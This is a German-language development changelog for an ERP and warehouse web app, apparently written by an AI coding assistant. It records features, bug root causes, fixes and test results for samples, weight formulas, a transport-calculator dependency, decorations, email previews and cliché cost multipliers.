  - `components/SamplesPage.js` (Shell) + `components/samples/{useSamples.js, SampleFilterBar.jsx, SampleTable.jsx, SampleAdjustModal.jsx}` nach dem Hook-plus-Subkomponenten-Muster. Filter (clientseitig, Optionen aus den geladenen Daten abgeleitet): Produktart, Material, Stärke, Druck, Farben, Kunde, Lieferant, Freitextsuche, Badge-Filter „Auf Lager"/„Aufgebraucht". Zeile aufklappbar mit `TemplateValuesDisplay`, editierbarem Lagerplatz/Notiz und der lazy nachgeladenen Bewegungshistorie.
  - `components/warehouse/SampleBookingModal.jsx` (neu) + Spalte „Muster" in `WarenEingangTab.js` (Button plus Badge mit der bereits gebuchten Menge, `colSpan` 8 → 9, Gruppen-Header-Zelle 1 → 2).
  - `Sidebar.js`: Untereintrag „Muster" unter Stammdaten, `/samples` zusätzlich im Auto-Expand-Array. `App.js`: Route mit `requiredModule="master_data"`.
- **Verifikation:** `backend/tests/test_samples.py` (neu, 15 Tests) – Anlage + IN-Bewegung, Zusammenfassung derselben Variante ohne Dublette, Restmengen-/Logistik-/Bestands-Guards, Korrektur setzt absolut, Packing-Item trägt `received − sample`, Löschen entfernt Bewegungen. Alle grün gegen das Docker-Backend, ebenso die Regressionssuiten `test_warehouse_incoming_logistics`, `test_warehouse_incoming_workflow`, `test_packing_warehouse_flow`, `test_send_to_warehouse_split`, `test_warehouse_outgoing` (47 passed / 19 skipped). Frontend: `npx craco build` → „Compiled successfully".
- **Nebenbefund (nicht gefixt):** `test_lager_pick.py` und `test_internal_warehouse.py` lassen angelegte Kunden liegen. Da `generate_customer_number` über `count + 1` zählt (`routes/helpers/numbering.py:69`), reißt jede Löschung eine Nummernlücke und der nächste `POST /customers` scheitert an einem Duplicate-Key. `test_samples.py` setzt `customer_number`/`supplier_number` deshalb explizit und räumt in einem `finally` auf.

### Feature: Gewichtsformel & Längenzuschläge direkt in der Produktmaske wählen – COMPLETED 2026-08-09
- **Anforderung:** Bei der Produkterstellung soll man Formel-Zuordnung und Längenzuschläge direkt auswählen können, statt danach nach Einstellungen → Geschäftsregeln → Gewichtsberechnung wechseln zu müssen.
- **Designentscheidung:** **Keine Kopie am Artikel.** Die Zuordnung bleibt dort, wo sie schon lebt – `business_rules.weight_calculation.formulas[].product_types` bzw. `.length_adjustments[].product_types` (kleingeschriebene Produktnamen). Die Produktmaske ist nur ein zweiter Zugang auf dieselben Daten. Damit funktionieren `utils/weight.py`, `services/logistics_service.py` und der Frontend-Spiegel `InquiryFormHelpers.js::computeWeight` unverändert weiter, und es entsteht keine zweite Wahrheit.
- **Backend:**
  - `routes/helpers/weight_rules.py` (neu): `normalize_product_key`, `read_weight_assignment`, `set_weight_assignment`, `rename_product_assignments`, `remove_product_assignments`, Konstante `ASSIGNMENT_LISTS` (weight_calculation.formulas, weight_calculation.length_adjustments, folientyp_mapping.mappings). Re-Export über `routes/helpers/__init__.py`.
  - `routes/articles.py`: `GET /articles/{id}/weight-assignment` (aktuelle Zuordnung + wählbare Formeln/Zuschläge) und `PUT /articles/{id}/weight-assignment` (Body `{formula_id, length_adjustment_ids}`). Das Produkt wird genau einer Formel zugeordnet; bei allen anderen Einträgen wird es entfernt, weil die Berechnung die *erste* passende Formel nimmt. Unbekannte IDs → 400; fehlt `weight_calculation` in der DB → 400 mit Verweis auf die Geschäftsregeln.
  - **Umbenennen** zieht die Zuordnung jetzt nach (`update_article` → `_sync_assignments_on_rename`). Vorher verlor ein umbenanntes Produkt still seine Formel. **Löschen** räumt die Zuordnung auf (`delete_article`, `bulk_delete_articles`) – verwaiste Einträge sind nicht harmlos, weil das Matching per Teilstring läuft und ein zurückgelassener Name später ein neues Produkt mitfangen kann.
- **Frontend:**
  - `article-detail/weightAssignment.js` (neu): Spiegel von `read_weight_assignment` für die Maske (auch für neue, noch nicht gespeicherte Produkte nutzbar).
  - `article-detail/WeightAssignmentCard.jsx` (neu) ersetzt die bisherige Nur-Lese-Karte „Formeln & Zuordnung": Select für die Gewichtsformel (inkl. Formel-Text und Einheit), Checkboxen für die Längenzuschläge (mit +mm und Material-Einschränkung), Folientyp weiterhin nur informativ.
  - `useArticleDetail.js`: eigener `weightAssignment`-State (die Zuordnung gehört nicht ins Artikel-Dokument), Sync aus den Geschäftsregeln außerhalb des Bearbeiten-Modus (Abbrechen setzt damit auch zurück), Speichern **nach** dem Artikel-Save, damit eine Umbenennung serverseitig schon durch ist. Ein Fehler beim Zuordnen lässt das Speichern des Produkts nicht scheitern, sondern meldet sich als eigener Toast.
- **Zwei Bugs nebenbei behoben:**
  1. Die alte Karte las `weight_calculation.length_surcharges` – der Schlüssel heißt `length_adjustments`. Längenzuschläge wurden dort also **nie** angezeigt.
  2. Die Karte matchte exakt (`pt === name`), die Berechnung matcht per Teilstring. Eine Regel wie „beutel", die auf „Headerbeutel" greift, war unsichtbar. Solche Treffer werden jetzt als Hinweis („greift bereits über die Regel …") ausgewiesen, statt „keine Zuordnung" zu behaupten.
- **Verifikation:** `backend/tests/test_article_weight_assignment.py` (neu, 12 Tests) – Optionsliste, Schreiben in die Geschäftsregeln, Formelwechsel entfernt die alte Zuordnung, Leeren, Idempotenz, unbekannte IDs → 400, 404 bei unbekanntem Artikel, Umbenennen zieht nach, Löschen räumt auf, geerbte Teilstring-Regel wird gemeldet. Zusätzlich direkt gegen `calculate_weight_per_1000` geprüft: ohne Zuordnung `None`, mit „flach" + Zuschlag 4.412 kg/1000 (200 × (300+3) mm, 80 µ, OPP), nach Wechsel auf „beutel" 8.736. Frontend: `npx craco build` → „Compiled successfully".

### Bugfix: Transportrechner rechnete nicht – fehlende Abhängigkeit httpx – COMPLETED 2026-08-09
- **Symptom:** Verkauf/Angebot → Transportrechner → „Berechnen" brachte nur „Transportkosten konnten nicht berechnet werden".
- **Root-Cause:** `routes/logistics.py` importierte `httpx` **innerhalb** der Endpunkt-Funktion, das Paket stand aber weder in `backend/requirements.txt` noch im Image (und auch nicht im nativen venv). Die App startete deshalb normal, erst der Klick lief in `ModuleNotFoundError: No module named 'httpx'` → HTTP 500. Aus dem Container-Log:
  `File "/app/routes/logistics.py", line 73, in calculate_transport_webhook / import httpx / ModuleNotFoundError`.
  Gegengeprüft: DNS und TLS-Handshake zu `hook.eu2.make.com` aus dem Container funktionieren, es fehlte allein das Paket. Der Endpunkt hat in dieser Umgebung **nie** funktioniert.
- **Zweiter betroffener Pfad:** `routes/purchase.py::_auto_calculate_transport` importiert ebenfalls `httpx`; dort verschluckte ein `except Exception` mit blossem `print()` den Fehler restlos – die automatische Transportberechnung nach Angebotserstellung war seit jeher still kaputt.
- **Warum kein Test angeschlagen hat:** `tests/test_transport_features.py:111-112` prüfte nur `status_code != 404` und `!= 405`. Ein 500er bestand diesen Test.
- **Fix 1 – Abhängigkeit:** `httpcore==1.0.9` und `httpx==0.27.2` in `requirements.txt` einsortiert (alphabetischer Freeze). Die übrigen httpx-Abhängigkeiten waren bereits gepinnt und kompatibel (`anyio`, `certifi`, `h11==0.16.0` passend zu httpcore 1.0.9, `idna`, `sniffio`). **Neues Image nötig** (`docker compose up -d --build backend`) – der sonst übliche `restart` reicht nicht, weil `site-packages` im Image liegen und nur `./backend` gemountet ist.
- **Fix 2 – Webhook-URL konfigurierbar:** Die URL stand hartcodiert in `logistics.py:80` **und** `purchase.py:2039`. Der vorgesehene Override las aus der Collection `db.settings` mit `{"type": "business_rules"}`, geschrieben werden die Geschäftsregeln aber nach `db.business_rules` (`settings.py:517-525`) – toter Code, griff nie. Ersetzt durch `get_transport_webhook_url()` in `routes/helpers/logistics.py` (Env-Variable `MAKE_TRANSPORT_WEBHOOK_URL`, bisheriger Wert als Default), genutzt von beiden Stellen; der tote `db.settings`-Block ist entfallen.
- **Fix 3 – Fehler sichtbar machen** (genau diese Lücke hat die Suche mühsam gemacht):
  - `logistics.py`: Modul-Logger, `try/except` um den Aufruf. Timeout → 502 „…nicht innerhalb von 30 s geantwortet", Verbindungsfehler → 502 mit Exception-Klasse, Status ≠ 200 → 502 plus Statuscode und die ersten 500 Zeichen der Antwort ins Log. Bewusst **502 statt Durchreichen des fremden Statuscodes**: abgelehnt hat der Upstream, nicht diese API – ein durchgereichter 401 von Make.com sähe sonst wie ein Auth-Problem der Wawi aus.
  - `purchase.py`: `print()` → `logger.warning(..., exc_info=True)`.
  - `useTransportCalculator.js`: `catch { }` → `catch (err)` mit `console.error` und `err.response?.data?.detail` im Toast; das komplett leere `catch {}` beim Zwischenspeichern protokolliert jetzt wenigstens.
  - `TransportCalculatorModal.js`: Bei leerer PLZ war der Button `disabled` und damit wortlos tot (`disabled:pointer-events-none`) – jetzt steht der Grund daneben. Neue Testids `transport-calculate-btn`, `transport-plz-hint`.
- **Verifikation:** Nach dem Rebuild `pip show httpx` → 0.27.2, keine `ModuleNotFoundError` mehr im Log, `POST /api/transport-calculations/webhook` → **200 OK** (vorher 500). `tests/test_transport_features.py` 7/7 grün, darunter der echte Make.com-Aufruf: „*Transport webhook returned results – Received 1 combination results*". Neuer `tests/test_transport_webhook_deps.py` (6 Tests, ohne externen Aufruf): httpx importierbar, httpx/httpcore in requirements deklariert, Webhook-URL Default/Override/leere Variable, Endpunkt ohne Token → 401. Fehlerpfad separat gegen eine tote URL geprüft → 502 „Transportrechner-Dienst nicht erreichbar (ConnectError)". Frontend `npx craco build` → „Compiled successfully".
- **Nicht enthalten (bewusst):** Guard gegen Nicht-Array-Antworten. Ist das Make.com-Szenario inaktiv, antwortet es mit HTTP 200 und dem Text `Accepted`; das Backend gibt dann `{"raw_response": "Accepted"}` zurück und die Oberfläche meldet „Erfolg", zeigt aber keine Preiszeile. Aktuell läuft das Szenario, deshalb zurückgestellt.

### Feature: „Schmücken" auch für Produkt-Template-Felder – COMPLETED 2026-08-09
- **Ausgangslage:** „Schmücken" hängt kundenspezifischen Freitext an eine Spezifikation an (Original bleibt, Zusatz kommt dahinter) und legt den Eintrag als wiederverwendbaren Katalogeintrag in `decorated_articles` ab. Schmückbar waren genau **zwei** Felder – `material` und `print_sides`. Die Begrenzung steckte an vier Stellen: der hartcodierten `DECORATION_FIELDS`-Liste in **beiden** Modals (`sales/quote/DecorateArticleModal.js:7-10`, `purchase/purchase-order-detail/DecorateArticleModal.js:6-9`), den zwei `_decorate(...)`-Aufrufen in `pdf_service.py:456,480` und der Anzeige in `shared/ProductSpecDisplay.js`. Das Backend-Modell war schon offen (`decorations: Dict[str, str]`).
- **Abgestimmte Entscheidungen:** Mehrfachfelder (`allow_multiple`) werden **je Instanz** geschmückt; Schmückungen erscheinen künftig **auch in E-Mails** (vorher ignorierte der E-Mail-Baustein `decorations` komplett), und zwar für Kern- wie Template-Felder.
- **Speicherformat – Namespace statt neuem Feld:** `decorations` bleibt flach, Template-Felder bekommen `tpl:<key>` bzw. `tpl:<key>#<instanz>`. Damit brauchte es **keine Modell- und keine Migrationsänderung**: `QuoteItem.decorations`, `DecoratedArticle`, die Kopierliste `SPEC_FIELDS` in `warehouse.py` und die Duplikatsprüfung in `POST /decorated-articles` laufen unverändert weiter. Der Instanz-Index zählt Positionen im **rohen** Array (nicht die gerenderten), sonst zeigt eine Schmückung auf die falsche Instanz, sobald eine davon leer ist.
- **Backend:**
  - `services/template_renderer.py`: `DECORATION_PREFIX`, `decoration_key()`, `apply_decoration()`; `build_template_specs`, `build_template_specs_html` und `build_template_values_compact` nehmen `decorations` entgegen und **fallen auf `item['decorations']` zurück**, wenn nichts übergeben wird – die Schmückung gehört zur Position, kein Aufrufer soll sie vergessen können. `split_group_specs` liest sie je Item, damit zwei Positionen mit gleichen Werten aber unterschiedlicher Schmückung nicht als „gemeinsam" zusammenfallen.
  - `services/pdf_service.py`: reicht `item['decorations']` an den Template-Renderer weiter.
  - `services/email_service.py`: neuer `_decorate`-Helfer analog zu `pdf_service`; angewandt in `_format_material_chunk` und `_format_print_chunk`, dazu Decorations an den Template-Pfad. Damit gilt „Original bleibt, Zusatz kommt dahinter" jetzt einheitlich in PDF, UI und Mail.
- **Frontend – drei geteilte Module statt weiterer Duplikate** (`components/shared/`): `templateSchema.js` (Loader + Cache, aus `TemplateValuesDisplay` herausgezogen – jetzt ein Cache statt zwei), `templateValueFormat.js` (`formatTemplateValueText`, `evaluateCondition`, `getPrimary/getAlternatives`; die Conditional-Logik lag vorher doppelt in `TemplateValuesDisplay` und `DynamicFormRenderer`), `decorationFields.js` (`buildDecoratableFields`, `decorationKey`, `pickApplicableDecorations`).
  - Beide Modals rendern jetzt über `buildDecoratableFields` (Kernfelder + sichtbare Template-Felder, Mehrfachfelder je Instanz aufgefächert), scrollbar ab vielen Feldern.
  - `TemplateValuesDisplay` bekam eine `decorations`-Prop und hängt den Zusatz lila an – gleiche Optik wie `ProductSpecDisplay`; übergeben in `QuoteItemCard` und `OrderItemCard`.
  - Zwei Altlasten mitgezogen: das Bestell-Modal sendete **kein** `source_specs` (deshalb fehlte im Kundenreiter der „Original → Ergänzung"-Pfeil) und keine `variant_number`; beim Übernehmen einer gespeicherten Schmückung werden jetzt nur Schlüssel übernommen, die es an dieser Position gibt – sonst schleppt eine Schmückung von einem Artikel mit anderem Template unsichtbare Fremdschlüssel mit.
- **Sichtbarkeit:** `buildDecoratableFields` filtert über `evaluateCondition`, bietet also nichts an, was im Beleg gar nicht erscheint (der Backend-Renderer filtert genauso).
- **Verifikation:** `backend/tests/test_decoration_template_fields.py` (neu, 13 Unit-Tests ohne Server) – Schlüsselformat, Zusatz am aufgelösten Options-Label statt am Rohwert, HTML-Escaping des Zusatzes, Zusatz hinter dem `(Alt: …)`-Block, nur die geschmückte Instanz ändert sich, Index zählt rohe Array-Positionen, Kompaktansicht, `split_group_specs` trennt unterschiedlich geschmückte Positionen, und – als Schutz für Bestandsbelege – **ohne Schmückung ist die Ausgabe bit-identisch zu vorher**. Zusammen mit `test_allow_multiple_renderer.py`, `test_decoration_name.py` und `test_template_fingerprint.py`: 34 passed. Frontend `npx craco build` → „Compiled successfully".
- **Vorgefundene Fehlschläge, unabhängig von dieser Änderung:** `test_purchase_inquiry_email.py` und `test_pdf_transport.py` arbeiten mit hartkodierten UUIDs aus der alten Emergent-Sandbox (404 in jeder frischen DB). `test_auto_slug_and_email_translations.py::test_email_preview_uses_translated_option_label` erwartet das Feld-**Label** „Inlay" im E-Mail-Vorschautext, die Vorschau nutzt dort aber die label-freie Kompaktansicht; die Übersetzungs-Zusicherung desselben Tests (Folie/Film/Folyo) läuft durch. Gegenprobe: die Aufrufstellen in `email_service.py` sind mit `git show HEAD:` identisch, der Code-Pfad wurde also nicht verändert.

### Bugfix: „Schmückung zurücksetzen" reagierte nicht (z-index) – COMPLETED 2026-08-10
- **Symptom:** Im Schmücken-Modal passierte beim Klick auf „Schmückung zurücksetzen" nichts.
- **Root-Cause:** Kein Logikfehler – `resetDecoration` ist unverändert. Die Rückfrage aus `hooks/useConfirm` rendert über den shadcn-`AlertDialog` mit dem Default **`z-50`**, die eigenen Modals der App liegen aber auf **`z-index: 1000`** (`.modal-overlay`, `App.css:277`). Der Bestätigungsdialog öffnete sich damit unsichtbar **hinter** dem Modal: `await confirm(...)` wartete auf eine Antwort, die nie kam. Weil die Overlay-Fläche zusätzlich `onClick={onClose}` trägt, schloss der nächste Klick sogar das Schmücken-Modal – das Bild „Button tot".
- **Fix:** `components/ui/alert-dialog.jsx` – Overlay und Content auf **`z-[1100]`**, also über `.modal-overlay`. Die Klasse steht literal in beiden `className`-Strings, damit der Tailwind-Scanner sie erzeugt (in einer Variable würde sie bei arbiträren Werten leicht durchrutschen). Verifiziert: `z-index:1100` liegt im gebauten CSS-Bundle.
- **Reichweite:** Betraf jeden `useConfirm`-Aufruf aus einem `.modal-overlay`-Modal heraus, nicht nur das Schmücken – u. a. `NoteTemplateManager`, `EmailAttachmentsPage`, `EmployeesPage`. Die eine Änderung behebt alle.
- **Geprüft und nicht betroffen:** Kein `.modal-overlay`-Modal nutzt shadcn-`Select`/`Popover`/`Dropdown` (die liegen ebenfalls auf `z-50` und hätten dasselbe Problem). Ebenenordnung jetzt: Toasts `z-[100]` < App-Modals `1000` < Bestätigungsdialog `1100`.

### Feature: Echte E-Mail-Vorschau für Angebot, AB und Bestellung – COMPLETED 2026-08-10
- **Ausgangslage:** Eine Vorschau gab es nur für Einkaufsanfragen (`GET/POST /purchase-inquiries/{id}/email-preview`). Angebot, Auftragsbestätigung und Bestellung liessen sich ausschliesslich durch **echtes Versenden** prüfen. Backlog-Punkt P2 in CLAUDE.md §10.
- **Kernentscheidung:** Vorschau und Versand laufen durch **denselben Helper**, sonst driftet die Vorschau irgendwann vom tatsächlichen Versand ab. Neu in `routes/sales.py::render_quote_email` (Angebot *und* AB, beide nutzen `generate_quote_email_html`) und `routes/purchase.py::render_purchase_order_email`. Beide liefern `(html, templates_map, kontakt_daten)`; die Versand-Endpunkte nutzen `templates_map` gleich fürs PDF weiter, es wird also nichts doppelt geladen.
- **Endpunkte (neu):** `POST /sales-quotes/{id}/email-preview`, `POST /order-confirmations/{id}/email-preview`, `POST /purchase-orders/{id}/email-preview`. Body `{language, message, subject}`, Antwort `{subject, html, language, attachment_name}`. `attachment_name` ist der Name des PDFs, das beim Versand angehängt würde — ohne das PDF dafür zu erzeugen.
- **Frontend:** eine geteilte Komponente `components/shared/EmailPreviewPanel.jsx`, eingebunden in `sales/quote/EmailModal.js` (deckt Angebot **und** AB ab, Endpunkt analog zum vorhandenen `sendEndpoint`-Schalter) und `purchase/purchase-order-detail/EmailModal.js`. Button „Vorschau anzeigen", danach „Aktualisieren" — bewusst kein Auto-Reload bei jedem Tastendruck.
- **Rendering im gesandboxten iframe** (`sandbox=""`, `srcDoc`) statt inline: die E-Mail bringt ein komplettes Dokument samt `<style>` mit, das sonst mit dem App-CSS kollidiert — und umgekehrt sähe die Vorschau nicht aus wie die Mail. Sanitisiert wird trotzdem per `DOMPurify.sanitize(html, { WHOLE_DOCUMENT: true })` (CLAUDE.md §7). Die bestehende Anfrage-Vorschau rendert nur ein Fragment (`positions_html`) und kommt deshalb ohne iframe aus.
- **Verifikation:** `backend/tests/test_email_preview.py` (neu, 10 Tests) — HTML enthält die Position, eigener Nachrichtentext schlägt durch, Sprache wird respektiert, unbekannte IDs → 404 für alle drei Belegarten, und explizit: **die Vorschau kommt ohne Empfänger aus, während der Versand ohne Empfänger 400 liefert**. Der Test legt Kunde, Lieferant, Bestellung, Schatten-Angebot und AB per `purchase-orders/quick-create` an und räumt in einem `finally` wieder auf; Kunden-/Lieferantennummern werden explizit gesetzt (Nummernkreis-Falle, siehe Eintrag zum Musterlager). Frontend `npx craco build` → „Compiled successfully".
- **Achtung für spätere Sessions:** `backend/.env` enthält einen **funktionierenden** `RESEND_API_KEY` und `SENDER_EMAIL`. Ein Aufruf von `POST /<beleg>/send-email` in dieser Umgebung **versendet echt** — kein Trockenlauf. Beim Umbau dieses Codes wurden dadurch versehentlich zwei Mails an `test@example.invalid` ausgelöst (Hard Bounces, kein Empfänger erreicht). Zum Prüfen des Renderings die Vorschau-Endpunkte nutzen, nicht den Versand.

### Feature: Klischee-Faktor je Farbanzahl – COMPLETED 2026-08-10
- **Anforderung:** Klischees (Druckplatten) fallen je Farbe an. Jede Option im Block **Farbanzahl** (Einstellungen → Produkt) bekommt eine ganze Zahl als Multiplikator; die effektiven Klischeekosten sind `cliche_costs × Faktor` und sollen überall angezeigt und in die Gesamtkosten eingerechnet werden.
- **Vorbefund:** Der Block „Farbanzahl" existierte bereits (`useProductSettings.js:10`), war nur zugeklappt und mangels Seed leer — zu bauen war das Zahlenfeld darin, nicht der Block. Zweiter Befund: **Klischeekosten flossen in gar keine Summe ein** — weder Positions- noch Belegsumme, weder Backend noch Frontend. Nur `pdf_service` addierte beim Rendern ein separates `cliche_total`. Oberfläche und PDF desselben Angebots zeigten deshalb unterschiedliche Nettobeträge.
- **Abgestimmte Entscheidungen:** (1) Klischeekosten × Faktor zählen künftig **überall** in die Summen — damit verschwindet die Abweichung, die Summen bestehender Belege steigen. (2) Der Faktor wird **zur Laufzeit** aufgelöst, nicht am Beleg eingefroren; Optionen ohne Zahl gelten als 1, gesetzte Faktoren wirken rückwirkend.
- **Backend:**
  - `models/settings.py`: `ProductPropertyOption.cliche_multiplier: Optional[int]` (analog zu `density`). Zwingend im Modell, sonst filtert das `response_model` der Produkteinstellungen das Feld wieder weg.
  - `utils/pricing.py`: `resolve_cliche_multiplier`, `calculate_item_cliche`, `sum_cliche`; `recalculate_totals` addiert den Klischee-Anteil auf das `subtotal`. `calculate_item_total` bleibt bewusst frei davon — das PDF rendert das Klischee als eigene Positionszeile und würde es sonst doppelt zählen.
  - `routes/helpers/pricing.py` (neu): `load_cliche_multipliers(db)`; einmal je Request laden, nicht je Beleg (Listen-Endpunkte).
  - Eingehängt in alle Summenstellen von `sales.py` und `purchase.py` (Angebot, AB aus Angebot/Bestellung/Quick-Create, Bestellung, Kombinieren, Lieferantensplit).
  - `pdf_service.py`: `set_cliche_multipliers` plus `_cliche_for(pos)`; die Klischeezeile weist den Faktor jetzt als Menge aus (`4 × 150,00 €`). An allen 9 Stellen, die `set_templates_data` aufrufen, wird der Setter mitgesetzt.
- **Frontend:** `utils/clicheCosts.js` als Spiegel, `components/shared/ClicheCostsDisplay.jsx` statt der sechs nahezu gleichen Blöcke in Einkaufsanfrage-, Angebots-/AB- und Bestell-Karte. Anzeige `150,00 € × 4 = 600,00 €`, bei Faktor 1 schlicht der Betrag. Klischee-Faktor-Feld in `PropertySection.js` mit **`onBlur`-Save** — `updateItemInline` schreibt nur lokalen State, ohne das ginge ein getippter Wert beim Wegnavigieren verloren (das Dichte-Feld erbt den Fix). Farbanzahl-Block ist jetzt aufgeklappt vorbelegt.
- **Zwei Fehler mitbehoben, die dabei aufgefallen sind:**
  1. **Schatten-Angebot aus `quick-create` hatte 1000-fach zu hohe Summen.** `qi["unit_price"]` bekam den Preis je 1000 statt je Stück; `GET /sales-quotes` rechnet daraus per Backfill `price_per_1000 = unit_price * 1000`. Ein Angebot mit 1.000 € Warenwert zeigte 1.000.000 €. Behoben in `purchase.py`, jetzt wird zusätzlich `price_per_1000` direkt gesetzt.
  2. Die AB-PDF hatte das Klischee-Label hartcodiert deutsch (`pdf_service.py`), eine englische/türkische AB zeigte „Klischeekosten zu". Nutzt jetzt `_get_cliche_label(language)` wie Angebot und Bestellung.
  Ausserdem vereinheitlicht: Angebot/AB zeigten das Klischee-Eingabefeld nur, wenn bereits ein Wert gesetzt war — jetzt im Bearbeiten-Modus immer sichtbar, wie in der Bestellung.
- **Stolperstein:** `db or get_db()` in `load_cliche_multipliers` liess das Backend hart abstürzen — Motor-`Database`-Objekte werfen bei Wahrheitstests `NotImplementedError`. Korrekt ist `get_db() if db is None else db`; jetzt in CLAUDE.md §7 vermerkt.
- **Verifikation:** `tests/test_cliche_multiplier.py` (14 Unit-Tests, kein Server) — Faktor-Auflösung inkl. ungültiger Werte (0/negativ/Text → 1), Multiplikation, abgelehnte Positionen zählen nicht, Summen mit/ohne Faktor, Steuer auf der neuen Basis, und als Schutz gegen Doppelzählung: `calculate_item_total` bleibt klischeefrei. `tests/test_cliche_multiplier_api.py` (5 Integrationstests) — Faktor überlebt den Roundtrip durch das `response_model`, Belegsumme enthält den multiplizierten Betrag, Positions-Gesamtpreis bleibt der reine Warenwert, ohne Faktor zählt der Grundbetrag, Faktoränderung wirkt rückwirkend. Gesamtlauf mit allen Suiten dieser Sitzung: **103 passed**. Frontend `npx craco build` → „Compiled successfully".

### Bugfix: Klischee-Faktor griff nicht — Anfrage-Ansichten – COMPLETED 2026-08-10
- **Meldung:** „Farbanzahl geht bei Verkauf→Einkauf verloren"; in Einkauf/Anfragen sind Druckseiten und Farbanzahl im Bearbeiten-Modus leer und zeigen fremde Optionen; beides fehlt in der Produktspezifikation.
- **Schlüssel zum Verständnis:** Die Optionen aus Einstellungen → Produkt tragen aus dem Label erzeugte **Slugs** (hier `fz`/`fz2` und `ds1`/`ds2`) — keine Zahlen und nicht `one_sided`/`two_sided`.
- **Ursache 1 (Regress aus dem Klischee-Umbau):** `purchase/inquiry/PurchaseInquiryItemCard.js` reichte `colorCountOptions` an `DeliveryFields` weiter, aber `RptSection` und `NoRptSection` nahmen den Prop nicht entgegen → `ReferenceError: colorCountOptions is not defined` bei **jeder Position ohne Varianten**. Ohne ErrorBoundary reisst das den React-Root mit; `craco build` sieht reine Laufzeitfehler nicht. Ein zweiter Treffer derselben Sorte steckte in `QuoteItemCard.js:555` (`QuoteVariantsSection`).
- **Ursache 2 (Altlast, aktive Datenbeschädigung):** Die Bearbeiten-Maske der Einkaufsanfrage war die einzige Stelle im Frontend mit **hartcodierten** Druckseiten (`one_sided`/`two_sided`) und einem **Zahlenfeld** statt Dropdown für die Farbanzahl. Die Slugs passten in keins von beidem → Felder leer, und beim Speichern wurde der richtige Wert überschrieben. In der DB nachgewiesen: `EA-2026-00002 color_count='8'` (Verkaufsanfrage: `'fz'`), `EA-2026-00001 print_sides='two_sided'` (Verkaufsanfrage: `'ds1'`). Danach fand `resolve_cliche_multiplier` die Option nicht mehr und rechnete mit Faktor 1 — das war das „geht verloren". Der Backend-Konvertierungsblock war unschuldig.
- **Ursache 3 (Altlast):** `shared/ProductSpecDisplay.js` verlangte `parseInt(item.color_count) > 0`; `parseInt('fz')` ist `NaN`, die Farbanzahl fiel raus und mit ihr oft die ganze Zeile „Druck". Jetzt `String(color_count) !== '0'` — Spiegel von `email_service.py::_format_print_chunk`. Das hartcodierte `-farbig`-Suffix ist entfallen (hätte „4-farbig-farbig" ergeben), der tote Prop `showBoxQuantity` ebenfalls.
- **Weitere Fixes:** `sales.py::convert-to-purchase` kopiert jetzt `cliche_costs` (fehlte in der expliziten Feldliste). `sales/salesinquiry/SalesInquiryItemCard.js` nutzt `ClicheCostsDisplay` statt eigener Formatierung — Verkauf/Anfragen zeigt damit denselben Faktor wie die übrigen Ansichten und wirft nicht mehr, wenn `cliche_costs` als String ankommt.
- **Neue Absicherung:** `frontend/eslint.undefcheck.mjs` — Flat-Config, die nur `no-undef` prüft. Das projekteigene ESLint 9 hat keine Konfiguration und ist sonst unbenutzbar; CRAs Build meldet undefinierte Bezeichner nicht. Genau dieser Lauf hat den zweiten Regress in `QuoteItemCard.js` gefunden. In CLAUDE.md §8 als Prüfschritt ergänzt.
- **Bewusst nicht angefasst:** `PurchaseInquiryDetailPage.js:113/:342` baut Formular und Anzeige der Einkaufsanfrage auf den Positionen der **Verkaufs**anfrage auf (Einkaufspositionen nur Fallback) — konsistent, solange die Verkaufsanfrage die Spezifikation führt. Ebenso offen: `update_purchase_inquiry` ersetzt `items` per `$set` ohne Merge, und der Rück-Sync überschreibt Felder bedingungslos mit `None`, wenn sie im Request fehlen.
- **Altdaten:** abgestimmt ohne Reparaturskript — die beiden überschriebenen Positionen wählt der Nutzer nach dem Fix von Hand neu aus.
- **Verifikation:** `test_cliche_multiplier_api.py` um `test_convert_to_purchase_keeps_print_specs_and_cliche` erweitert (color_count, print_sides und cliche_costs überstehen das Verschieben). Gesamtlauf aller Suiten dieser Sitzung: **102 passed, 2 skipped**. `npx craco build` grün, `no-undef`-Lauf über `src/**`: **0 Fehler**.

### Bugfix: Farbanzahl-Änderung in Einkauf/Anfragen wurde nicht übernommen – COMPLETED 2026-08-10
- **Meldung:** Farbanzahl von `fz` auf `fz2` ändern und speichern → Änderung wirkungslos. Steht der Wert von Anfang an auf `fz2`, rechnet der Klischee-Faktor korrekt.
- **Root-Cause:** `PurchaseInquiryDetailPage` baut **Anzeige** (`:344 displayItems`) und **Bearbeiten-Formular** (`:116 initializeEditForm`) aus den Positionen der **Verkaufs**anfrage; die Einkaufspositionen sind nur Fallback. Der Rück-Sync in `update_purchase_inquiry` übertrug bisher nur `cliche_costs`, Lieferzeiten und Lieferant. Eine im Einkauf geänderte Spezifikation landete also korrekt in `purchase_inquiries`, wurde aber nie angezeigt und beim nächsten Öffnen aus der Verkaufsanfrage wieder überschrieben. Das war der im vorherigen Eintrag bewusst offengelassene Punkt — er ist jetzt als eigentliche Ursache aufgeschlagen.
- **Fix:** Neue Konstante `SYNC_PURCHASE_TO_SALES_FIELDS` in `routes/purchase.py`; der Rück-Sync spiegelt zusätzlich die in der Einkaufsmaske editierbare Spezifikation (`material`, `material_thickness`, `print_sides`, `color_count`, Maße, `compound_materials`, `template_*`). Damit bleibt die Verkaufsanfrage die eine Quelle der Spezifikation und die Änderung ist überall sichtbar. **Semantische Folge:** eine Spezifikationsänderung im Einkauf ändert die Verkaufsanfrage mit — was der bisherigen Logik entspricht, die Preis-, Lieferanten- und Lieferzeitfelder schon so behandelt.
- **Zweiter Fehler mitbehoben:** Der Sync schrieb `s_item[key] = p_item.get(key)` — ein PUT ohne diese Felder leerte damit die Spezifikation der Verkaufsanfrage. Jetzt wird nur übernommen, was tatsächlich im Request steht (`if key in p_item`).
- **Verifikation:** zwei neue Integrationstests in `test_cliche_multiplier_api.py` — `test_editing_color_count_in_purchase_syncs_back_to_sales` (stellt den gemeldeten Ablauf nach) und `test_partial_update_does_not_wipe_sales_spec`. Gesamtlauf: **104 passed, 2 skipped**.
- **Hintergrundwissen:** Eine Position hat nur dann Varianten, wenn sie **Material-Alternativen** oder **Staffelmengen** trägt (`VariantsTable.js:43`: `if (materials.length <= 1 && quantities.length <= 1) return []`). Eine Position ohne beides ist der Testfall für den zuvor behobenen ReferenceError.

### Feature: Positions-Dateien mit Anzeigenamen in zentraler Kundenablage – COMPLETED 2026-08-10
